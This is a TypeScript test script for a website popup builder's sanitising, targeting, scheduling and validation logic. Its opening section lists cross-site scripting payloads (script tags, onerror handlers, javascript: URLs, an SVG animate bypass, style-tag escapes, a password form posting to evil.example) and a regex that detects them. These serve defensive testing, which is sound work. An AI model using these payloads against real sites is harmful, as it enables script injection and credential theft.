// Popup checks (docs/popups/plan.md): no code gets through in what an admin
// pastes, the ready-made pieces are filled in safely, the summary sentence says
// what the rules do, and a popup that can't work can't go live. Pure logic for
// now: no database, no site. Steps 3 and 4 add theirs here.
//
//   node --import tsx scripts/security/popups-checks.mts

import { cleanBody, cleanCss, cleanOwn, hasScript } from "../../lib/popups/clean.ts";
import { contrast, forPhone, hardToRead, layoutOf, type CodeInfo, type Popup } from "../../lib/popups/model.ts";
import { isFor, mayShow, openNow, showsOn, type Account, type Visitor } from "../../lib/popups/match.ts";
import { LINK_PAGES, pageOf, POPUP_PAGES } from "../../lib/popups/pages.ts";
import { countdownText, fillPieces, fillText, type PieceData } from "../../lib/popups/pieces.ts";
import { PRESETS } from "../../lib/popups/presets.ts";
import { DEFAULT_RULES, describe, fromIndiaInput, isLink, problems, toIndiaInput, type Condition, type ConditionKey, type RuleNames } from "../../lib/popups/rules.ts";

let failures = 0;
function check(id: string, name: string, ok: boolean, detail = "") {
  if (!ok) failures++;
  console.log(`${ok ? "PASS" : "FAIL"}  ${id.padEnd(4)} ${name}${detail ? `  (${detail})` : ""}`);
}

/* ---- nothing runs ---- */
const ATTACKS = [
  `<script>alert(1)</script>`,
  `<SCRIPT SRC=//evil.example/x.js></SCRIPT>`,
  `<img src=x onerror=alert(1)>`,
  `<a href="javascript:alert(1)">x</a>`,
  `<a href=" java\tscript:alert(1)">x</a>`,
  `<a href="data:text/html,<script>alert(1)</script>">x</a>`,
  `<svg><script>alert(1)</script></svg>`,
  `<svg onload=alert(1)><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>`,
  `<iframe srcdoc="<script>alert(1)</script>"></iframe>`,
  `<object data="x"></object><embed src="x">`,
  `<form action="https://evil.example"><input name=password><button>Go</button></form>`,
  `<meta http-equiv="refresh" content="0;url=https://evil.example"><base href="https://evil.example/">`,
  `<link rel=stylesheet href="https://evil.example/x.css">`,
  `<math><mtext><img src=x onerror=alert(1)></mtext></math>`,
  `<style></style><img src=x onerror=alert(1)></style>`,
  `<div style="x" onclick="alert(1)" onpointerenter=alert(1)>x</div>`,
  // sanitize-html GHSA-8g6g-w2rq-xcmc (fixed in 2.18.2): SMIL attributeName with an extra colon
  `<svg><a><animate attributeName="xlink:href:x" values="javascript:alert(1)"/><set attributeName="href:" to="javascript:alert(1)"/><text>x</text></a></svg>`,
];
const BAD = /<script|<iframe|<object|<embed|<form|<input|<meta|<base|<link|\son[a-z]+\s*=|javascript:|java\s+script:|data:text/i;
for (const [id, name, clean] of [
  ["N1", "the editor's text", cleanBody],
  ["N2", "someone's own HTML", cleanOwn],
] as const) {
  const through = ATTACKS.filter((a) => BAD.test(clean(a)));
  check(id, `no code, frames, forms or redirects get through in ${name}`, through.length === 0, through.length ? `let through: ${through.join(" , ")}` : `${ATTACKS.length} tried`);
}
const CSS_OUT = ["</style><img src=x onerror=alert(1)>", "</sty</style>le>", "</sty<style></style>le>", "a{}<!--</style>-->", "</STYLE ><script>alert(1)</script>"].map((x) => cleanCss(x));
check("N3", "CSS can't leave its style tag, however it's split up", CSS_OUT.every((x) => !x.includes("<")), CSS_OUT.join(" | "));
check("N7", "ordinary CSS is untouched", cleanCss("<style>.a > .b { color: red; content: '\\201C'; }</style>") === ".a > .b { color: red; content: '\\201C'; }");
check("N4", "the editor notices pasted JavaScript, and not ordinary words", hasScript("<script>") && hasScript(`<b onclick="x">`) && hasScript(`<a href="javascript:x">`) && !hasScript("<p>Ask about your onboarding = day one</p>"));
const design = cleanOwn(`<!doctype html><html><head><title>Not shown</title><style>.a{color:red}</style></head><body><div class="a" id="b" style="padding:4px"><h1>Hi</h1><a href="#main">Go</a><a href="https://x.example">Out</a><svg viewBox="0 0 2 2"><path d="M0 0"/></svg></div></body></html>`);
check("N5", "a real pasted design keeps its styles, shapes and links", /<style>\.a\{color:red\}<\/style>/.test(design) && /class="a"/.test(design) && /viewBox/.test(design) && /href="#main"/.test(design) && !/Not shown/.test(design), design.slice(0, 90));
check("N6", "links out open a new tab safely; links in our site don't", /href="https:\/\/x\.example"[^>]*target="_blank"[^>]*noopener/.test(design) && !/target/.test(cleanBody(`<a href="/pricing" target="_blank">x</a>`)));

/* ---- the pieces ---- */
const data: PieceData = { firstName: `<img src=x onerror=alert(1)>`, planName: "Pro & co", code: "NEWYEAR20", endsAt: "2026-12-31T18:29:00.000Z" };
const filled = fillPieces(`<p>Hi {{first_name}} on {{plan_name}}: {{code}} {{countdown}}</p><a href="/pricing?code={{code}}">x</a>`, data);
check("C1", "a name with HTML in it stays text", !/<img/i.test(filled) && filled.includes("&lt;img"));
check("C2", "the code gets a Copy button, and goes into a link as plain words", /data-popup-copy/.test(filled) && filled.includes(`href="/pricing?code=NEWYEAR20"`));
check("C3", "someone who isn't logged in reads normally", fillText("Hi {{first_name}}, about {{plan_name}}", { firstName: null, planName: null, code: "", endsAt: null }) === "Hi there, about your plan");
const at = Date.parse("2026-12-29T16:16:51.000Z");
check("C4", "the countdown counts, and stops at zero", countdownText(data.endsAt!, at) === "2d 02h 12m 09s" && countdownText(data.endsAt!, at + 10 ** 10) === "0m 00s" && countdownText(data.endsAt!, Date.parse(data.endsAt!) - 65_000) === "1m 05s", countdownText(data.endsAt!, at));

/* ---- the sentence ---- */
const code = (endsAt: string | null): CodeInfo => ({ status: "active", startsAt: null, endsAt, about: "20% off" });
const NAMES: RuleNames = { plans: { pro: "Pro" }, codes: { NEWYEAR20: code("2026-12-31T18:29:00.000Z"), ALWAYS: code(null), OLD: code("2026-01-01T00:00:00.000Z"), USED: { ...code(null), status: "used_up" }, PAUSED: { ...code(null), status: "paused" }, LATER: { ...code(null), status: "scheduled", startsAt: "2027-01-05T00:00:00.000Z" } } };
const NOW = Date.parse("2026-12-20T06:00:00.000Z");
const is = (key: ConditionKey, not = false, value = "", n = 30): Condition => ({ id: key, key, not, value, n });
const popup = (over: Partial<Popup> = {}, rules: Record<string, unknown> = {}): Popup => {
  const base = structuredClone(DEFAULT_RULES) as unknown as Record<string, unknown>;
  for (const [k, v] of Object.entries(rules)) base[k] = Array.isArray(v) ? v : { ...(base[k] as object), ...(v as object) };
  return { id: "x", name: "x", status: "draft", held: "", final: false, area: "public", priority: 1, startsAt: null, endsAt: null, code: "", shown: 0, clicked: 0, design: PRESETS[0].design, content: { ...PRESETS[0].content, body: "<p>Words</p>" }, ...over, rules: base as unknown as Popup["rules"] };
};
const says = (id: string, name: string, p: Popup, want: string) => check(id, name, describe(p, NAMES) === want, describe(p, NAMES));
says("S1", "the starting rules", popup(), "Shows on every public page to everyone, 5 seconds after the page opens, once every 7 days. It stops for anyone who clicks it.");
says(
  "S2",
  "the example from the plan",
  popup({ endsAt: "2026-12-31T18:29:00.000Z" }, { pages: { mode: "some", list: ["/pricing"] }, groups: [[is("login", true)]], open: { seconds: 10 }, often: { stopAfterClick: false } }),
  "Shows on Pricing to people who aren't logged in, 10 seconds after the page opens, once every 7 days, until December 31, 2026.",
);
says(
  "S3",
  "groups, not, hours and a code",
  popup({ area: "dashboard", code: "NEWYEAR20", startsAt: "2026-12-24T18:30:00.000Z" }, { pages: { except: ["/settings"] }, groups: [[is("plan", false, "pro"), is("planEnds", false, "", 1)], [is("age", true, "", 60)]], open: { kind: "scroll", percent: 40 }, often: { kind: "visit", max: 3, stopAfterClick: false }, hours: { days: [5, 1, 2, 3, 4], from: "09:00", to: "18:30" } }),
  "Shows on every dashboard page, except Settings, to people who are on Pro and have a plan ending within 1 day, or who joined more than 60 days ago, after they scroll 40% of the page, once per visit, up to 3 times in all, on weekdays, between 9:00 AM and 6:30 PM, from December 25, 2026. It ends with the code NEWYEAR20.",
);
says("S4", "on a click, how often doesn't apply", popup({}, { open: { kind: "click" }, often: { max: 5 } }), "Shows on every public page to everyone, when they click its link.");
says("S5", "pages outside the chosen part of the site aren't claimed", popup({ area: "public" }, { pages: { mode: "some", list: ["/leads", "/pricing"], contains: ["salary"] }, often: { kind: "once" } }), "Shows on Pricing and pages with “salary” in the address to everyone, 5 seconds after the page opens, only once.");

/* ---- what stops it going live ---- */
const texts = (p: Popup) => problems(p, NAMES, NOW).map((x) => x.text);
const body = (c: Partial<Popup["content"]>) => ({ content: { ...PRESETS[0].content, ...c } });
check("P1", "every ready-made design can go live as it is", PRESETS.every((x) => texts(popup({ design: x.design, content: x.content, code: "ALWAYS" })).length === 0));
const cases: [string, Popup, RegExp][] = [
  ["nothing written", popup(body({ heading: " ", body: "<p><br></p>" })), /what the popup says/],
  ["a main button with nowhere to go", popup(body({ button: { label: "Go", action: "open", href: "" } })), /main button needs a page/],
  ["a main button with a dangerous address", popup(body({ button: { label: "Go", action: "open", href: "javascript:alert(1)" } })), /main button needs a page/],
  ["an address that leaves our site by stealth", popup(body({ button: { label: "Go", action: "open", href: "//evil.example" } })), /main button needs a page/],
  ["a code piece with no code", popup(body({ body: "<p>{{code}}</p>" })), /choose one/],
  ["a countdown to nothing", popup({ ...body({ body: "<p>{{countdown}}</p>" }), code: "ALWAYS" }), /countdown needs an end/],
  ["a code that has ended", popup({ code: "OLD" }), /code has ended/],
  ["a code that's used up", popup({ code: "USED" }), /used up/],
  ["a code that's paused", popup({ code: "PAUSED" }), /is paused/],
  ["a code that no longer exists", popup({ code: "GONE" }), /no longer exists/],
  ["a code that hasn't started", popup({ code: "LATER" }), /starts on January 5, 2027/],
  ["no page chosen", popup({}, { pages: { mode: "some" } }), /at least one page/],
  ["only pages from the other part of the site", popup({}, { pages: { mode: "some", list: ["/leads"] } }), /at least one page/],
  ["the dashboard for people who aren't logged in", popup({ area: "dashboard" }, { groups: [[is("login", true)]] }), /Nobody can match/],
  ["an account rule for people who aren't logged in", popup({}, { groups: [[is("login", true), is("paid")]] }), /Nobody can match/],
  ["leaving, on phones only", popup({}, { groups: [[is("device", false, "phone")]], open: { kind: "exit" } }), /only on computers/],
  ["an end before its start", popup({ startsAt: "2026-12-30T00:00:00.000Z", endsAt: "2026-12-29T00:00:00.000Z" }), /after the start/],
  ["an end in the past", popup({ endsAt: "2026-12-01T00:00:00.000Z" }), /has passed/],
  ["one time without the other", popup({}, { hours: { from: "09:00" } }), /both times/],
  ["an empty campaign", popup({}, { groups: [[is("campaign")]] }), /Fill in/],
  ["a plan that no longer exists", popup({}, { groups: [[is("plan", false, "gone")]] }), /Choose a plan/],
];
for (const [i, [name, p, want]] of cases.entries()) check(`P${i + 2}`, `stopped: ${name}`, texts(p).some((t) => want.test(t)), texts(p).join(" | "));
check("P89", "every page on the button's list works, and is there once", LINK_PAGES.every((x) => isLink(x.path)) && new Set(LINK_PAGES.map((x) => x.path)).size === LINK_PAGES.length && POPUP_PAGES.every((x) => LINK_PAGES.includes(x)), `${LINK_PAGES.length} pages`);
check("P88", "a popup that waits for its code's start is fine", texts(popup({ code: "LATER", startsAt: "2027-01-05T00:00:00.000Z" })).length === 0);
check("P90", "one group that can match is enough", texts(popup({}, { groups: [[is("login", true), is("paid")], [is("paid", true)]] })).length === 0);
check("P91", "a countdown to its code's end is fine", texts(popup({ ...body({ body: "<p>{{countdown}}</p>" }), code: "NEWYEAR20" })).length === 0);

const apply = body({ button: { label: "Go", action: "apply", href: "/pricing" } });
check("P92", "a button that fills in the code needs discount links on, and a page of ours", problems(popup({ ...apply, code: "ALWAYS" }), { ...NAMES, linksOff: true }, NOW).some((x) => /discount links are off/.test(x.text)) && texts(popup({ ...apply, code: "ALWAYS" })).length === 0 && texts(popup({ ...body({ button: { label: "Go", action: "apply", href: "https://example.com" } }), code: "ALWAYS" })).some((t) => /page of ours/.test(t)));
check("P93", "people who aren't logged in never joined, so no account age can match them", texts(popup({}, { groups: [[is("login", true), is("age", true)]] })).some((t) => /Nobody can match/.test(t)));

/* ---- where ---- */
const on = (area: Popup["area"], pages: object, path: string) => showsOn(popup({ area }, { pages }), path);
check("W1", "never where it would get in the way", ["/login", "/signup", "/forgot-password", "/reset-password", "/privacy", "/terms", "/refunds", "/cancellation", "/renew", "/unsubscribe", "/jmp-admin/popups", "/influencer", "/mock-interviews/ai/session/abc", "/mock-interviews/ai/prepare/abc", "/nowhere", "pricing", "//evil.example"].every((x) => pageOf(x) === null && !on("both", {}, x)), ["/login", "/renew", "//evil.example"].map((x) => JSON.stringify(pageOf(x))).join());
check("W2", "every page that can be chosen is known, and counts for itself", POPUP_PAGES.every((p) => pageOf(p.path)?.page === p.path && pageOf(p.path)?.area === p.area && on(p.area, { mode: "some", list: [p.path] }, p.path)));
check("W3", "a page includes the pages under it, and Home is only Home", on("public", { mode: "some", list: ["/career-advice"] }, "/career-advice/resume-tips") && !on("public", { mode: "some", list: ["/"] }, "/pricing") && on("public", { mode: "some", list: ["/"] }, "/") && !on("dashboard", { mode: "some", list: ["/outreach"] }, "/outreached"));
check("W4", "each part of the site keeps to itself", !on("public", {}, "/leads") && !on("dashboard", {}, "/pricing") && on("both", {}, "/leads") && on("both", {}, "/pricing") && on("dashboard", {}, "/support"));
check("W5", "pages left out, and text in the address", !on("public", { except: ["/pricing"] }, "/pricing") && on("public", { except: ["/pricing"] }, "/about") && on("public", { mode: "some", contains: ["SALARY"] }, "/career-advice/salary-talk") && !on("public", { mode: "some", contains: ["salary"] }, "/about"));
check("W6", "numbers are kept for a page, not for each address under it", pageOf("/career-advice/resume-tips")?.page === "/career-advice" && pageOf("/mock-interviews/report/123")?.page === "/mock-interviews" && pageOf("/mock-interviews/ai/new")?.page === "/mock-interviews/ai");

/* ---- hours, in India ---- */
const monday9 = Date.parse("2026-12-21T09:00:00+05:30");
const hours = (days: number[], from = "", to = "") => ({ days, from, to });
check("T1", "days and hours are India's", openNow(hours([1], "09:00", "18:00"), monday9) && !openNow(hours([1], "09:00", "18:00"), monday9 - 1000) && !openNow(hours([0]), monday9) && openNow(hours([]), monday9));
check("T2", "it closes on the hour, and late Sunday in London is Monday here", !openNow(hours([], "09:00", "18:00"), Date.parse("2026-12-21T18:00:00+05:30")) && openNow(hours([1]), Date.parse("2026-12-20T20:00:00Z")));

/* ---- who ---- */
const account = (over: Partial<Account> = {}): Account => ({ plan: { id: "pro", free: false }, planEndsAt: new Date(NOW + 5 * 86_400_000), joinedAt: new Date(NOW - 10 * 86_400_000), paid: true, interview: false, ...over });
const visitor = (over: Partial<Visitor> = {}): Visitor => ({ device: "computer", campaign: "", from: "", account: null, usedCode: false, ...over });
const match = (g: Condition[][], v: Partial<Visitor>) => isFor(g, visitor(v), NOW);
const me = { account: account() };
const free = { account: account({ plan: { id: "free", free: true }, paid: false }) };
const over = { account: account({ planEndsAt: new Date(NOW - 1000) }) };
const people: [string, boolean][] = [
  ["no conditions is everyone", match([], {}) && match([[]], me)],
  ["logged in, and not", match([[is("login")]], me) && !match([[is("login")]], {}) && match([[is("login", true)]], {}) && !match([[is("login", true)]], me)],
  ["free, paid, a certain plan", match([[is("plan", false, "free")]], free) && !match([[is("plan", false, "free")]], me) && match([[is("plan", false, "paid")]], me) && match([[is("plan", false, "pro")]], me) && !match([[is("plan", false, "pro")]], free)],
  ["an ended plan is only 'ended'", match([[is("plan", false, "ended")]], over) && !match([[is("plan", false, "paid")]], over) && !match([[is("plan", false, "pro")]], over) && !match([[is("plan", false, "ended")]], me)],
  ["a visitor is on no plan", !match([[is("plan", false, "free")]], {}) && match([[is("plan", true, "pro")]], {})],
  ["new and older accounts", match([[is("age", false, "", 10)]], me) && !match([[is("age", false, "", 9)]], me) && match([[is("age", true, "", 9)]], me)],
  ["a visitor has no account age, either way", !match([[is("age", false, "", 30)]], {}) && !match([[is("age", true, "", 30)]], {})],
  ["a plan ending soon", match([[is("planEnds", false, "", 5)]], me) && !match([[is("planEnds", false, "", 4)]], me) && !match([[is("planEnds", false, "", 30)]], over) && !match([[is("planEnds", false, "", 30)]], { account: account({ planEndsAt: null }) })],
  ["has paid, taken an interview, used the code", match([[is("paid")]], me) && match([[is("paid", true)]], free) && match([[is("interview", true)]], me) && match([[is("usedCode")]], { ...me, usedCode: true }) && match([[is("usedCode", true)]], me)],
  ["device, campaign and site", match([[is("device", false, "phone")]], { device: "phone" }) && !match([[is("device", false, "phone")]], {}) && match([[is("campaign", false, "New-Year")]], { campaign: "new-year" }) && !match([[is("campaign", false, "new")]], { campaign: "new-year" }) && match([[is("from", false, "google.")]], { from: "www.google.co.in" })],
  ["everything in a group, any one group", !match([[is("login"), is("paid")]], free) && match([[is("login"), is("paid")], [is("plan", false, "free")]], free)],
  ["an empty condition matches nobody", !match([[is("campaign")]], { campaign: "" }) && !match([[is("from")]], { from: "x.com" })],
];
for (const [i, [name, ok]] of people.entries()) check(`M${i + 1}`, name, ok);

/* ---- how often ---- */
const DAYS = 86_400_000;
const often = (kind: "always" | "visit" | "days" | "once", o = {}) => ({ kind, days: 7, max: null, stopAfterClick: true, ...o });
const was = (o = {}) => ({ times: 1, at: NOW - 3 * DAYS, clicked: false, visit: 1, ...o });
check("O1", "never seen, always allowed", (["always", "visit", "days", "once"] as const).every((k) => mayShow(often(k), undefined, 1, NOW)));
check("O2", "once ever, and every time", !mayShow(often("once"), was(), 2, NOW) && mayShow(often("always"), was(), 1, NOW));
check("O3", "once per visit", !mayShow(often("visit"), was(), 1, NOW) && mayShow(often("visit"), was(), 2, NOW) && mayShow(often("visit"), was(), null, NOW));
check("O4", "every so many days, to the second", !mayShow(often("days"), was(), 2, NOW) && !mayShow(often("days"), was({ at: NOW - 7 * DAYS + 1000 }), 2, NOW) && mayShow(often("days"), was({ at: NOW - 7 * DAYS }), 2, NOW));
check("O5", "a limit on the total, and it stops after a click", !mayShow(often("always", { max: 3 }), was({ times: 3 }), 2, NOW) && mayShow(often("always", { max: 3 }), was({ times: 2 }), 2, NOW) && !mayShow(often("always"), was({ clicked: true }), 2, NOW) && mayShow(often("always", { stopAfterClick: false }), was({ clicked: true }), 2, NOW));

/* ---- dates and design ---- */
check("D1", "dates are typed and kept in India time", fromIndiaInput("2026-12-31T23:59") === "2026-12-31T18:29:00.000Z" && toIndiaInput("2026-12-31T18:29:00.000Z") === "2026-12-31T23:59" && fromIndiaInput("nonsense") === null);
check("D2", "every ready-made design can be read", PRESETS.every((p) => hardToRead(p.design).length === 0), PRESETS.filter((p) => hardToRead(p.design).length).map((p) => `${p.name}: ${hardToRead(p.design)}`).join(", "));
check("D3", "contrast matches the standard's own examples", Math.abs(contrast("#000000", "#ffffff") - 21) < 0.01 && Math.abs(contrast("#777777", "#ffffff") - 4.48) < 0.01);
check("D4", "phones never get a side-by-side picture", PRESETS.every((p) => !["image-left", "image-right"].includes(layoutOf(forPhone(p.design)))));

console.log(failures ? `\n${failures} check(s) failed` : "\nAll popup checks passed");
process.exit(failures ? 1 : 0);
